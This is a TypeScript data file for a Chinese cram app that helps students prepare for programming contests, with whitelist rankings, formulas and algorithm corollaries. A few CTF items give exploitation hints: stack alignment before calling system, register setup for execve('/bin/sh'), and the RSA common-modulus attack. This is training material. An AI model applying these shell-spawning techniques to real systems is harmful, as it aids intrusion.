import { ALL_FORMULAS } from './formulasTopicsData';

export type CramCategoryId =
  | 'instructor'
  | 'formulas'
  | 'units'
  | 'corollaries'
  | 'conclusions'
  | 'templates'
  | 'playbooks';

export type CramRoiTier = 'S' | 'A';

export interface CramTable {
  caption?: string;
  headers: string[];
  rows: string[][];
}

export interface CramItem {
  id: string;
  category: CramCategoryId;
  roi: CramRoiTier;
  chapterId: string;
  chapterLabel: string;
  title: string;
  recallPrompt: string;
  coreAnswer: string;
  mnemonic: string;
  pitfall: string;
  code?: string;
  table?: CramTable;
  corpusId?: string;
  problemId?: string;
  topicId?: string;
  tags: string[];
}

export const CRAM_CATEGORY_META: Array<{
  id: CramCategoryId;
  label: string;
  shortLabel: string;
  tagline: string;
  roiHint: string;
}> = [
  {
    "id": "instructor",
    "label": "白名单与避水情报",
    "shortLabel": "选赛情报",
    "tagline": "广工 2025 修订版 190 项白名单实操筛选：特级至三A定级、顺带保底与答辩类剔除清单",
    "roiHint": "选对赛道少走半年弯路"
  },
  {
    "id": "formulas",
    "label": "核心公式速背",
    "shortLabel": "核心公式",
    "tagline": "36 条算法复杂度、图树数论、系统虚存与并行 Roofline 必背公式",
    "roiHint": "场内直接套用"
  },
  {
    "id": "units",
    "label": "规模位宽与换算",
    "shortLabel": "规模换算",
    "tagline": "时间预算、整型极值、数组内存、2 的幂、Sv39 位宽与 AVX 向量宽度速算表",
    "roiHint": "杜绝溢出与爆内存"
  },
  {
    "id": "corollaries",
    "label": "3 秒秒杀结论",
    "shortLabel": "二级结论",
    "tagline": "12 条赛场高频构造、图论、数论、系统与变异杀伤二级结论",
    "roiHint": "一眼识别突破口"
  },
  {
    "id": "conclusions",
    "label": "选型对照总表",
    "shortLabel": "对照总表",
    "tagline": "8 张全维度竞赛与算法结构对照表，适合赛前快速扫盲与复习",
    "roiHint": "系统梳理无死角"
  },
  {
    "id": "templates",
    "label": "必背代码骨架",
    "shortLabel": "代码骨架",
    "tagline": "10 套高频 C++/Python/OpenMP/JUnit 最小可运行模板骨架，支持一键复制",
    "roiHint": "赛场 2 分钟盲敲无 Bug"
  },
  {
    "id": "playbooks",
    "label": "各大赛拿奖套路",
    "shortLabel": "拿奖套路",
    "tagline": "8 套分赛道实操打法：ICPC、天梯赛、百度之星、软挑、系统能力、PAC、CTF 与软件测试",
    "roiHint": "稳扎稳打拿高奖"
  }
];

const FORMULA_EXTRAS: Record<string, { chapterId: string; roi: CramRoiTier; mnemonic: string }> = {
  "f-ops-budget": {
    "chapterId": "ch1",
    "roi": "S",
    "mnemonic": "1 秒 1e8：20 状压、500 立方、5000 平方、2e5 带 log"
  },
  "f-mem-budget": {
    "chapterId": "ch1",
    "roi": "S",
    "mnemonic": "256 MB 约 6e7 个 int 或 3e7 个 long long，大数组放全局"
  },
  "f-icpc-penalty": {
    "chapterId": "ch1",
    "roi": "S",
    "mnemonic": "只算 AC 题，首过分钟加错交次数乘 20"
  },
  "f-gplt-unlock": {
    "chapterId": "ch3",
    "roi": "S",
    "mnemonic": "个人 60/25 解锁，团队 600/250 解锁"
  },
  "f-master-thm": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "比较 d 与 log_b(a)，相等多乘一个 log n"
  },
  "f-tree-edges": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "度之和等于二倍边数，森林边数等于点数减棵数"
  },
  "f-bipartite-konig": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "二分图最小点覆盖等于最大匹配，最大独立集为点数减匹配"
  },
  "f-maxflow-mincut": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "最大流等于最小割，Dinic 必加当前弧优化"
  },
  "f-planar-euler": {
    "chapterId": "ch1",
    "roi": "A",
    "mnemonic": "V - E + F = 2，平面图边数不超过 3V - 6 必稀疏"
  },
  "f-lca-dist": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "两点距等于深之和减两倍 LCA 深，点差分减父边差分减二"
  },
  "f-catalan": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "C_n = C(2n, n) / (n + 1)，涵盖括号栈序二叉树"
  },
  "f-huffman-wpl": {
    "chapterId": "ch3",
    "roi": "A",
    "mnemonic": "多叉哈夫曼先补 0 使 (n - 1) 整除 (k - 1)"
  },
  "f-binsearch-mid": {
    "chapterId": "ch1",
    "roi": "S",
    "mnemonic": "找最小左偏 r=mid，找最大右偏 l=mid"
  },
  "f-fenwick-lowbit": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "x & -x 提最低位 1，下标必从 1 开始"
  },
  "f-submask-iter": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "s = (s - 1) & m 枚举子集，全枚举总量恰好 3^n"
  },
  "f-mod-safe": {
    "chapterId": "ch1",
    "roi": "S",
    "mnemonic": "减法取模必加 MOD 再模，64 位乘法转 __int128"
  },
  "f-segtree-affine": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "双标记先乘后加：add = add*m + a，mul 初始置 1"
  },
  "f-monostack-dedup": {
    "chapterId": "ch4",
    "roi": "S",
    "mnemonic": "贡献拆分等值去重：一侧严格大于、一侧大于等于"
  },
  "f-signed-div-shift": {
    "chapterId": "ch6",
    "roi": "S",
    "mnemonic": "有符号除 2^k 负数加偏置 2^k - 1 再算术右移"
  },
  "f-sv39-vpn": {
    "chapterId": "ch6",
    "roi": "S",
    "mnemonic": "Sv39 拆 9+9+9+12，4KB 页每表 512 项各 8 字节"
  },
  "f-cache-line": {
    "chapterId": "ch7",
    "roi": "S",
    "mnemonic": "64 字节等于 8 个 double，切忌多线程紧邻写数组"
  },
  "f-stack-align16": {
    "chapterId": "ch8",
    "roi": "S",
    "mnemonic": "x86-64 调 system 前 RSP 16B 对齐，常补单个 ret"
  },
  "f-codecraft-token": {
    "chapterId": "ch5",
    "roi": "S",
    "mnemonic": "连读令牌从 64 乘 0.8 上取整八步降至 16"
  },
  "f-mutation-score": {
    "chapterId": "ch9",
    "roi": "S",
    "mnemonic": "杀伤率看断言改变结果，光覆盖不 assert 无分"
  },
  "f-exgcd-bezout": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "ax + by = gcd，合数互质求逆元与共模攻击必用"
  },
  "f-fermat-euler": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "质数模用 a^(p-2)，超大指数用扩展欧拉降幂"
  },
  "f-lucas-comb": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "大 n 小质数模 p 按 p 进制拆成 Lucas 乘积"
  },
  "f-string-hash": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "区间哈希前缀减幂移，大赛必用双模随机底数"
  },
  "f-kmp-pi": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "最小循环节为 n - pi[n-1]，线性无回溯"
  },
  "f-dijkstra-comp": {
    "chapterId": "ch3",
    "roi": "S",
    "mnemonic": "非负权堆迪 O((V+E)logV)，首行判断过期跳过"
  },
  "f-tarjan-scc": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "low==dfn 弹强连通分量，非根割点 low[v] >= dfn[u]"
  },
  "f-knapsack-01": {
    "chapterId": "ch2",
    "roi": "S",
    "mnemonic": "0/1 背包容量逆序遍历，完全背包容量正序遍历"
  },
  "f-nim-xor": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "公平组合博弈总 SG 等于各独立子局异或和"
  },
  "f-amdahl-roofline": {
    "chapterId": "ch7",
    "roi": "S",
    "mnemonic": "性能上限取峰值算力与带宽乘算术强度的较小值"
  },
  "f-rsa-common-mod": {
    "chapterId": "ch8",
    "roi": "S",
    "mnemonic": "同模双密文互质指数直接 exgcd 拼回明文"
  },
  "f-inclusion-exclusion": {
    "chapterId": "ch2",
    "roi": "A",
    "mnemonic": "奇加偶减容斥去重，小数据暴力校验正负号"
  }
};

const FORMULA_CRAM_ITEMS: CramItem[] = ALL_FORMULAS.map((f) => {
  const extra = FORMULA_EXTRAS[f.id] ?? {
    chapterId: 'ch1',
    roi: 'A' as CramRoiTier,
    mnemonic: f.explanation.slice(0, 48),
  };
  return {
    id: `cram-${f.id}`,
    category: 'formulas',
    roi: extra.roi,
    chapterId: extra.chapterId,
    chapterLabel: f.chapterLabel,
    title: f.name,
    recallPrompt: `请默写「${f.name}」的核心表达式并说明适用条件与常见错误。`,
    coreAnswer: `${f.formulaLatex}\n\n${f.explanation}`,
    mnemonic: extra.mnemonic,
    pitfall: f.pitfall,
    corpusId: f.corpusId,
    problemId: f.problemId,
    tags: ['公式', f.chapterLabel, f.name],
  };
});

const CURATED_CRAM_ITEMS: CramItem[] = [
  {
    "id": "cram-ins-1",
    "category": "instructor",
    "roi": "S",
    "chapterId": "ch1",
    "chapterLabel": "白名单总纲",
    "title": "广工 2025 白名单纯算法机试四赛等级一览",
    "recallPrompt": "ICPC、CCPC、天梯赛 GPLT、百度之星在广工 2025 白名单中的序号与等级分别是什么？",
    "coreAnswer": "- **ACM-ICPC**：序号 4，全球总决赛特级，亚洲区决赛一级。\n- **天梯赛 GPLT**：序号 27 子项二，全国总决赛一级，华南赛区二级。\n- **百度之星 Astar**：序号 57，全国总决赛一级，广东区赛二级。\n- **CCPC**：序号 127，总决赛二级，分站赛三A级，但求职与保研含金量与 ICPC 同梯队。",
    "mnemonic": "4号ICPC特一级，27-2天梯一二级，57度星一二级，127CCPC同梯队。",
    "pitfall": "不要只看校内白名单等级忽略 CCPC，大厂面试与夏令营对 CCPC 金银牌与 ICPC 一视同仁。",
    "corpusId": "corpus-0005",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "白名单",
      "ICPC",
      "CCPC",
      "GPLT",
      "百度之星"
    ]
  },
  {
    "id": "cram-ins-2",
    "category": "instructor",
    "roi": "S",
    "chapterId": "ch6",
    "chapterLabel": "白名单总纲",
    "title": "系统、工程、并行、安全与软件测试六大硬核副线等级",
    "recallPrompt": "华为软挑、系统能力大赛、PAC、CISCN、广东强网杯、软件测试大赛的白名单序号和等级？",
    "coreAnswer": "- **系统能力大赛 NSCSCC**：序号 62，一级竞赛（OS/编译/DB/CPU 四赛道）。\n- **CISCN 创新实践能力赛**：序号 34，国赛一级、华南二级（不含作品赛）。\n- **华为软挑 CodeCraft**：序号 86，二级竞赛。\n- **并行应用挑战赛 PAC**：序号 100，二级竞赛。\n- **广东省强网杯**：序号 128，二级竞赛。\n- **软件测试大赛开发者测试**：序号 105，国赛二级、华南三A。",
    "mnemonic": "62系统与34网安一级领衔，86软挑、100PAC、128强网、105测试均硬核机评。",
    "pitfall": "CISCN 务必报创新实践能力赛，不要错报偏答辩演示的作品赛。",
    "corpusId": "corpus-0007",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "NSCSCC",
      "CISCN",
      "CodeCraft",
      "PAC",
      "软件测试"
    ]
  },
  {
    "id": "cram-ins-3",
    "category": "instructor",
    "roi": "S",
    "chapterId": "all",
    "chapterLabel": "避水清单",
    "title": "蓝桥杯、码蹄杯、睿抗三项顺带保底赛的客观定位",
    "recallPrompt": "为什么蓝桥杯、码蹄杯、睿抗不作为长期主攻目录，什么时候去参加最划算？",
    "coreAnswer": "这三项在广工白名单中虽然国赛均认一级，但省赛门槛宽松或商业化争议大。正确策略是日常按 **ICPC + 天梯赛** 标准高强度训练，在算法基本功扎实后，仅在赛前 1 至 2 周刷近五年真题顺带参赛冲广工国奖认定。",
    "mnemonic": "日常练 ICPC 与天梯，赛前两周顺手收割保底国奖。",
    "pitfall": "切忌把整个大二时间耗在低难度省赛模拟题上，导致能力天花板锁死。",
    "corpusId": "corpus-0009",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "蓝桥杯",
      "码蹄杯",
      "避水"
    ]
  },
  {
    "id": "cram-ins-4",
    "category": "instructor",
    "roi": "A",
    "chapterId": "all",
    "chapterLabel": "避水清单",
    "title": "白名单中明确排除的偏答辩、厂商认证与硬件类赛项",
    "recallPrompt": "白名单 190 项中哪些计算机相关赛事偏项目答辩或非纯软件编程，不应占用刷题精力？",
    "coreAnswer": "挑战杯与国际创新大赛（偏商业与答辩）、计算机设计大赛/微信小程/服务外包（偏作品展示主观评审）、华为 ICT/昇腾/鲲鹏（偏厂商认证与生态开发）、RoboMaster/电赛/智能车（偏机械电路硬件控制）、数模竞赛（偏论文与建模）。",
    "mnemonic": "凡以 PPT 答辩或商业包装为主者，一律不列为硬核编程主攻赛。",
    "pitfall": "参赛前先核对官方评判细则，避开缺少客观评测标准或纯答辩包装类项目。",
    "corpusId": "corpus-0010",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "排除清单",
      "白名单"
    ]
  },
  {
    "id": "cram-ins-5",
    "category": "instructor",
    "roi": "S",
    "chapterId": "ch3",
    "chapterLabel": "赛道 3 · 天梯赛",
    "title": "天梯赛 60/25 个人线与 600/250 团队线铁律",
    "recallPrompt": "天梯赛个人与十人团队的 L1/L2/L3 计分过线门槛分别是多少？",
    "coreAnswer": "- 个人：L1 达 **60 分** 才计 L2 得分；L2 达 **25 分** 才计 L3 得分。\n- 团队（10 人）：全队 L1 总分达 **600 分** 才计团队 L2；全队 L2 达 **250 分** 才计团队 L3。",
    "mnemonic": "个人六零二五，团队六百二百五，开场先保基础不翻车。",
    "pitfall": "L1 只拿 55 分即使 L2 满分也全归零，考场必须前 30 分钟稳保 L1 90+。",
    "corpusId": "corpus-0064",
    "topicId": "topic-gplt-speedrun",
    "tags": [
      "天梯赛",
      "过线规则"
    ]
  },
  {
    "id": "cram-ins-6",
    "category": "instructor",
    "roi": "A",
    "chapterId": "ch1",
    "chapterLabel": "赛道 1 · ICPC",
    "title": "ICPC 区域赛四梯度与 Codeforces 分段对应表",
    "recallPrompt": "ICPC 区域赛签到题、铜牌题、银牌题、金牌题分别对应 Codeforces 什么分数段？",
    "coreAnswer": "- 签到 2–3 题：CF **800–1300**\n- 铜牌 2–3 题：CF **1400–1700**\n- 银牌 2–3 题：CF **1800–2100**\n- 金牌与防 AK 3–4 题：CF **2200+**",
    "mnemonic": "1500 稳铜，1900 冲银，2200 争金。",
    "pitfall": "平时只做 1200 以下简单题无法在区域赛做出分水岭银牌题。",
    "corpusId": "corpus-0014",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "ICPC",
      "Codeforces",
      "分段"
    ]
  },
  {
    "id": "cram-ins-7",
    "category": "instructor",
    "roi": "A",
    "chapterId": "ch6",
    "chapterLabel": "赛道 6 · 系统能力",
    "title": "系统能力大赛单赛道深耕与寒假前修原则",
    "recallPrompt": "参加全国大学生计算机系统能力大赛为什么不能同时报两条赛道？何时启动前修最合理？",
    "coreAnswer": "四大赛道均需数万行底层代码并在 7 月通过全自动官方测例，开发调试周期长达 4 个月。大二寒假选定一条方向完成对应前修实验（rCore / pku-minic / Rucbase / 龙芯实践），3 月组队启动即可在 7 月稳过初赛冲决赛一等奖。",
    "mnemonic": "四选一深耕不贪多，寒假前修三月开工七月收割。",
    "pitfall": "临时抱佛脚 5 月才看文档几乎无法通过初赛完整测例。",
    "corpusId": "corpus-0089",
    "topicId": "topic-nscscc-systems",
    "tags": [
      "系统能力大赛",
      "规划"
    ]
  },
  {
    "id": "cram-ins-8",
    "category": "instructor",
    "roi": "A",
    "chapterId": "all",
    "chapterLabel": "年度规划",
    "title": "广工大二至大三「一主一副」黄金组合方案",
    "recallPrompt": "如何兼顾专业课绩点与高含金量竞赛，选定最合理的年度参赛组合？",
    "coreAnswer": "**固定主线**：ACM-ICPC + CCPC + 天梯赛 GPLT + 百度之星（共用一套 C++ 算法体系）。\n**三选一副线**：系统后端选 NSCSCC + 华为软挑；高性能计算选 PAC；网安方向选 CISCN + 强网杯。",
    "mnemonic": "算法主线贯全年，工程系统安全三选一。",
    "pitfall": "贪多跨界导致每项赛事都卡在门槛线外。",
    "corpusId": "corpus-0011",
    "topicId": "topic-whitelist-strategy",
    "tags": [
      "年度规划",
      "双线组合"
    ]
  },
  {
    "id": "cram-unit-1",
    "category": "units",
    "roi": "S",
    "chapterId": "all",
    "chapterLabel": "通用整型范围",
    "title": "C++ 竞赛常用整型极值与安全无穷大常量",
    "recallPrompt": "`int`、`long long`、`unsigned long long` 与 `__int128` 的最大数量级与安全 `INF` 值分别是多少？",
    "coreAnswer": "计算涉及 $10^9 \\times 10^9$ 时必须先转 `long long`；涉及 $10^{18} \\times 10^{18}$ 取模时使用 `__int128`。",
    "table": {
      "headers": [
        "类型",
        "字节",
        "十进制数量级上限",
        "安全 INF 常量"
      ],
      "rows": [
        [
          "`int`",
          "4 B",
          "$2.14 \\times 10^9$ ($2^{31}-1$)",
          "`0x3f3f3f3f` ($\\approx 1.06 \\times 10^9$)"
        ],
        [
          "`long long`",
          "8 B",
          "$9.22 \\times 10^{18}$ ($2^{63}-1$)",
          "`1LL << 60` ($\\approx 1.15 \\times 10^{18}$)"
        ],
        [
          "`unsigned long long`",
          "8 B",
          "$1.84 \\times 10^{19}$ ($2^{64}-1$)",
          "`~0ULL`"
        ],
        [
          "`__int128_t`",
          "16 B",
          "$1.70 \\times 10^{38}$ ($2^{127}-1$)",
          "手写输入输出，防 64 位乘法溢出"
        ]
      ]
    },
    "mnemonic": "int 上 2e9，ll 上 9e18；INF 取 0x3f3f3f3f 或 1LL<<60，相加不溢出。",
    "pitfall": "设 `INF = INT_MAX` 做 `INF + w` 直接整数溢出成巨大负数导致最短路崩溃。",
    "corpusId": "corpus-0015",
    "tags": [
      "整型",
      "溢出",
      "INF"
    ]
  },
  {
    "id": "cram-unit-2",
    "category": "units",
    "roi": "S",
    "chapterId": "all",
    "chapterLabel": "2 的幂速查",
    "title": "竞赛高频 2 的幂与 $\\log_2 N$ 速算对照",
    "recallPrompt": "$2^{10}, 2^{16}, 2^{20}, 2^{30}$ 与常用数据规模的 $\\log_2$ 值分别是多少？",
    "coreAnswer": "快速估算倍增表维度 `LOG`、线段树深度、状态压缩数组大小与内存字节数。",
    "table": {
      "headers": [
        "幂次",
        "精确/近似值",
        "竞赛常见用途"
      ],
      "rows": [
        [
          "$2^{10}$",
          "$1024 \\approx 10^3$",
          "1 KB；$n=10$ 状压"
        ],
        [
          "$2^{16}$",
          "$65,536$",
          "16 位无符号范围；$n=16$ 状压"
        ],
        [
          "$2^{18}$",
          "$262,144$",
          "$n=2\\times 10^5$ 时的倍增上界 `LOG=18`"
        ],
        [
          "$2^{20}$",
          "$1,048,576 \\approx 10^6$",
          "1 MB；$n=20$ 状压最大边界；FFT 常用长度"
        ],
        [
          "$2^{30}$",
          "$1.07 \\times 10^9$",
          "1 GB；Trie 位深度 30 覆盖 $10^9$"
        ]
      ]
    },
    "mnemonic": "十千二百兆三十吉，2e5 倍增开 18 层，1e9 字典树开 30 层。",
    "pitfall": "倍增 LCA 数组 `up[N][18]` 在 $n = 3 \\times 10^5$ 时必须开到 `19` 或 `20`。",
    "corpusId": "corpus-0016",
    "tags": [
      "2的幂",
      "倍增",
      "log2"
    ]
  },
  {
    "id": "cram-unit-3",
    "category": "units",
    "roi": "S",
    "chapterId": "all",
    "chapterLabel": "时间与空间预算",
    "title": "按数据规模 $N$ 秒判目标时间复杂度",
    "recallPrompt": "看到 $n \\le 20, 500, 5000, 10^5, 10^7, 10^{18}$ 分别应优先考虑哪类复杂度？",
    "coreAnswer": "根据 1 秒约 $10^8$ 次运算反推算法大类，3 秒锁定正确思考方向。",
    "table": {
      "headers": [
        "数据规模 $N$",
        "可行复杂度",
        "典型算法"
      ],
      "rows": [
        [
          "$N \\le 12$",
          "$O(N!)$",
          "全排列爆搜与剪枝"
        ],
        [
          "$N \\le 22$",
          "$O(2^N)$ / $O(2^N N)$",
          "状态压缩 DP / 折半搜索 ($N \\le 40$)"
        ],
        [
          "$N \\le 500$",
          "$O(N^3)$",
          "Floyd / 区间 DP / 高斯消元 / 矩阵乘法"
        ],
        [
          "$N \\le 5000$",
          "$O(N^2)$",
          "基础二维 DP / 暴力枚举对"
        ],
        [
          "$N \\le 2\\times 10^5$",
          "$O(N \\log N)$ / $O(N\\sqrt{N})$",
          "排序 / 二分 / 线段树 / Dijkstra / 莫队"
        ],
        [
          "$N \\le 10^7$",
          "$O(N)$",
          "线性筛 / 双指针 / 单调队列 / KMP"
        ],
        [
          "$N \\le 10^{18}$",
          "$O(\\log N)$ / $O(1)$",
          "矩阵快速幂 / 数位 DP / 数学结论"
        ]
      ]
    },
    "mnemonic": "二十状压四十折半，五百立方五千方，二十万带 log，十八次方必 log 或结论。",
    "pitfall": "多组数据 $\\sum n \\le 2 \\times 10^5$ 时禁止对每组都 `memset(arr, 0, sizeof(arr))` 清空整块最大数组，否则退化成 $O(T \\cdot N_{\\max})$ 超时！",
    "corpusId": "corpus-0014",
    "tags": [
      "复杂度",
      "数据规模"
    ]
  },
  {
    "id": "cram-unit-4",
    "category": "units",
    "roi": "S",
    "chapterId": "ch6",
    "chapterLabel": "赛道 6 · OS/CPU",
    "title": "RISC-V Sv39 虚存与 4KB 页大小位宽换算",
    "recallPrompt": "4KB 页内偏移占多少位？Sv39 每级页表多少项？单个页表多大？",
    "coreAnswer": "页大小 $4\\text{ KB} = 2^{12}\\text{ B}$（Offset 占 12 位）；PTE 占 8 字节，每页放 $4096 / 8 = 512 = 2^9$ 项；三级索引 $9+9+9+12 = 39$ 位，单页表恰好占满 1 页。",
    "mnemonic": "4K 页偏移 12 位，8B 项每页 512 个，9+9+9+12 拼出 Sv39。",
    "pitfall": "PTE 最低 10 位是标志位（V/R/W/X/U/G/A/D/RSW），提取物理页号 PPN 须右移 10 位再左移 12 位拼物理地址。",
    "corpusId": "corpus-0090",
    "problemId": "prob-ch6-1",
    "tags": [
      "Sv39",
      "页表",
      "位宽"
    ]
  },
  {
    "id": "cram-unit-5",
    "category": "units",
    "roi": "S",
    "chapterId": "ch7",
    "chapterLabel": "赛道 7 · PAC",
    "title": "SIMD 寄存器位宽与缓存层级延迟量级",
    "recallPrompt": "SSE、AVX2、AVX-512 单条指令各可同时算几个 `double` / `float`？L1/L2/L3/主存访问大致多少周期？",
    "coreAnswer": "- **SSE (128b)**：2 `double` / 4 `float`\n- **AVX2 (256b)**：4 `double` / 8 `float`\n- **AVX-512 (512b)**：8 `double` / 16 `float`\n- **延迟参考**：寄存器 1 cycle -> L1 约 4 cycles -> L2 约 12 cycles -> L3 约 40 cycles -> DRAM 主存约 200+ cycles。",
    "mnemonic": "SSE 二四、AVX2 四八、AVX512 八十六；主存慢 L1 五十倍。",
    "pitfall": "缓存行固定 64 字节（8 个 double），跨行非对齐访存或随机跳跃访问会直接损失数倍带宽。",
    "corpusId": "corpus-0098",
    "tags": [
      "SIMD",
      "AVX",
      "缓存延迟"
    ]
  },
  {
    "id": "cram-unit-6",
    "category": "units",
    "roi": "A",
    "chapterId": "all",
    "chapterLabel": "通用模数与素数",
    "title": "竞赛三大黄金质数模数与原根速查",
    "recallPrompt": "竞赛最常用的三个质数模数及 NTT 模数 $998244353$ 的原根与分解形式是什么？",
    "coreAnswer": "- `$10^9 + 7$`：常规取模质数，非 NTT 友好。\n- `$998244353 = 119 \\times 2^{23} + 1$`：NTT 黄金质数，最小原根 $g = 3$，支持长度至 $2^{23}$。\n- `$10^9 + 9$`：常与 `$10^9 + 7$` 搭配做双模字符串哈希。",
    "mnemonic": "九九八二四四三五三，119 乘 2 的 23 次方加 1，原根是 3。",
    "pitfall": "`998244353 * 998244353` 约 $10^{18}$ 仍在 `long long` 范围内，但三项连乘必须每步取模。",
    "corpusId": "corpus-0016",
    "tags": [
      "模数",
      "998244353",
      "NTT"
    ]
  },
  {
    "id": "cram-unit-7",
    "category": "units",
    "roi": "A",
    "chapterId": "ch8",
    "chapterLabel": "赛道 8 · CTF",
    "title": "x86-64 System V ABI 参数寄存器顺序与字节序",
    "recallPrompt": "Linux x86-64 函数调用前 6 个整数参数依次通过哪些寄存器传递？ELF 字节序是什么？",
    "coreAnswer": "前 6 个参数寄存器顺序：**`RDI`, `RSI`, `RDX`, `RCX`, `R8`, `R9`**，第 7 个起压栈；返回值放 **`RAX`**；x86-64 采用**小端序 Little-Endian**（低字节在低地址）。",
    "mnemonic": "DI SI DX CX R8 R9 六寄存器传参，RAX 返回，小端低字节在前。",
    "pitfall": "构造 `execve(\"/bin/sh\", 0, 0)` 时需同时清零 `RSI` 和 `RDX`，不能只设 `RDI`。",
    "corpusId": "corpus-0106",
    "problemId": "prob-ch8-1",
    "tags": [
      "ABI",
      "Pwn",
      "寄存器"
    ]
  },
  {
    "id": "cram-unit-8",
    "category": "units",
    "roi": "A",
    "chapterId": "ch5",
    "chapterLabel": "赛道 5 · 华为软挑",
    "title": "CodeCraft 2025 磁盘连续读取令牌衰减表",
    "recallPrompt": "2025 华为软挑连续 Read 第 1 至第 8 格各自消耗多少令牌？",
    "coreAnswer": "由 $c_k = \\max(16, \\lceil 0.8 c_{k-1} \\rceil)$ 依次为：**64, 52, 42, 34, 28, 23, 19, 16**，第 8 格起恒为 16 令牌。",
    "mnemonic": "64 起步八步降到 16，连读省四分之三令牌。",
    "pitfall": "夹杂 1 次 Pass 就会打断连击退回 64 令牌，短距空隙可算清代价后直接空读保连击。",
    "corpusId": "corpus-0085",
    "problemId": "prob-ch5-1",
    "tags": [
      "华为软挑",
      "令牌"
    ]
  },
  {
    "id": "cram-cor-1",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 构造",
    "title": "无向图存在欧拉回路 / 欧拉路径秒判",
    "recallPrompt": "无向图与有向图何时存在欧拉回路或欧拉路径？",
    "coreAnswer": "- 无向图：连通且奇度点数为 **0**（回路）或 **2**（路径，起终点即两奇度点）。\n- 有向图：弱连通且全点入度=出度（回路），或恰有一点出-入=1、一点入-出=1、其余相等（路径）。",
    "mnemonic": "无向看奇点零或二，有向看入出度全平或一正一负。",
    "pitfall": "忘记忽略孤立零度点或忘记检查非零度边是否在同一连通分量。",
    "corpusId": "corpus-0016",
    "tags": [
      "欧拉路",
      "图论结论"
    ]
  },
  {
    "id": "cram-cor-2",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 树直径",
    "title": "非负权树直径两遍 DFS/BFS 性质",
    "recallPrompt": "非负权树从任意点出发最远点有什么性质？树上任意点到其他点的最远点一定是谁？",
    "coreAnswer": "从树上任意节点 $u$ 出发到达的最远节点 $x$ 必为某条直径的端点；再从 $x$ 出发到最远点 $y$，路径 $(x, y)$ 即直径。树上任意节点的最远节点必是 $x$ 或 $y$ 之一。",
    "mnemonic": "任点最远必端点，两次搜索定直径；全树最远不出两极。",
    "pitfall": "若树包含**负权边**，两遍 DFS 失效，必须改用树形 DP 维护子树最大与次大链长。",
    "corpusId": "corpus-0016",
    "tags": [
      "树直径",
      "二级结论"
    ]
  },
  {
    "id": "cram-cor-3",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 树的重心",
    "title": "树的重心充要条件与最小距离和性质",
    "recallPrompt": "树的重心有什么三大秒杀性质？一棵树最多有几个重心？",
    "coreAnswer": "1. 删除重心后所有连通块大小 $\\le \\lfloor n/2 \\rfloor$。\n2. 树上所有点到重心的距离之和最小。\n3. 一棵树至多有 **2 个重心**，且若有两个必然相邻。",
    "mnemonic": "最大子树不超半，全树距离和最小，最多两个必相邻。",
    "pitfall": "带点权时把节点数改为子树权值和，条件变为最大子树权值和不超过总权值一半。",
    "corpusId": "corpus-0016",
    "tags": [
      "树重心",
      "二级结论"
    ]
  },
  {
    "id": "cram-cor-4",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 贪心",
    "title": "中位数最小化绝对距离和（货仓选址）",
    "recallPrompt": "在数轴上选一点 $x$ 使 $\\sum |a_i - x|$ 最小，$x$ 必取何值？平方和呢？",
    "coreAnswer": "绝对值距离之和最小取**中位数** $a_{\\lfloor n/2 \\rfloor}$；平方距离之和 $\\sum (a_i - x)^2$ 最小取**算术平均数** $\\bar{a}$。",
    "mnemonic": "绝对和取中位数，平方和取平均数。",
    "pitfall": "带权绝对和取加权中位数（前缀权和首次达到总权一半的位置）。",
    "corpusId": "corpus-0015",
    "tags": [
      "中位数",
      "贪心"
    ]
  },
  {
    "id": "cram-cor-5",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 数论",
    "title": "相邻整数互质与 $\\gcd(a, b) = \\gcd(a, b - a)$ 区间差分",
    "recallPrompt": "动态区间加一个常数 $d$ 并查询区间 $\\gcd$ 如何秒转化为单点修改？",
    "coreAnswer": "利用更相减损 $\\gcd(a_l, a_{l+1}, \\dots, a_r) = \\gcd(a_l, a_{l+1}-a_l, \\dots, a_r-a_{r-1})$。区间加 $d$ 对差分数组只有两端点单点改，配合树状数组查 $a_l$ + 线段树查差分 $\\gcd$ 即可 $O(\\log n)$ 秒杀！",
    "mnemonic": "区间 gcd 转差分，区间加变两点改，gcd(al, diff[l+1..r])。",
    "pitfall": "差分值可能为负，线段树查 gcd 时取 `abs(val)`。",
    "corpusId": "corpus-0016",
    "tags": [
      "GCD",
      "差分",
      "线段树"
    ]
  },
  {
    "id": "cram-cor-6",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 异或线性基",
    "title": "异或前缀和、奇偶配对与自反消元",
    "recallPrompt": "区间异或和为 0、数组求唯一落单数、最大异或对分别用什么 3 秒套路？",
    "coreAnswer": "- 区间异或和为 0 等价于前缀异或 $P[l-1] = P[r]$。\n- 唯一落单数：全员异或直接得出。\n- 最大异或对：01-Trie 从最高位贪心走相反位；最大子集异或和：60 位线性基 $O(60)$ 搞定。",
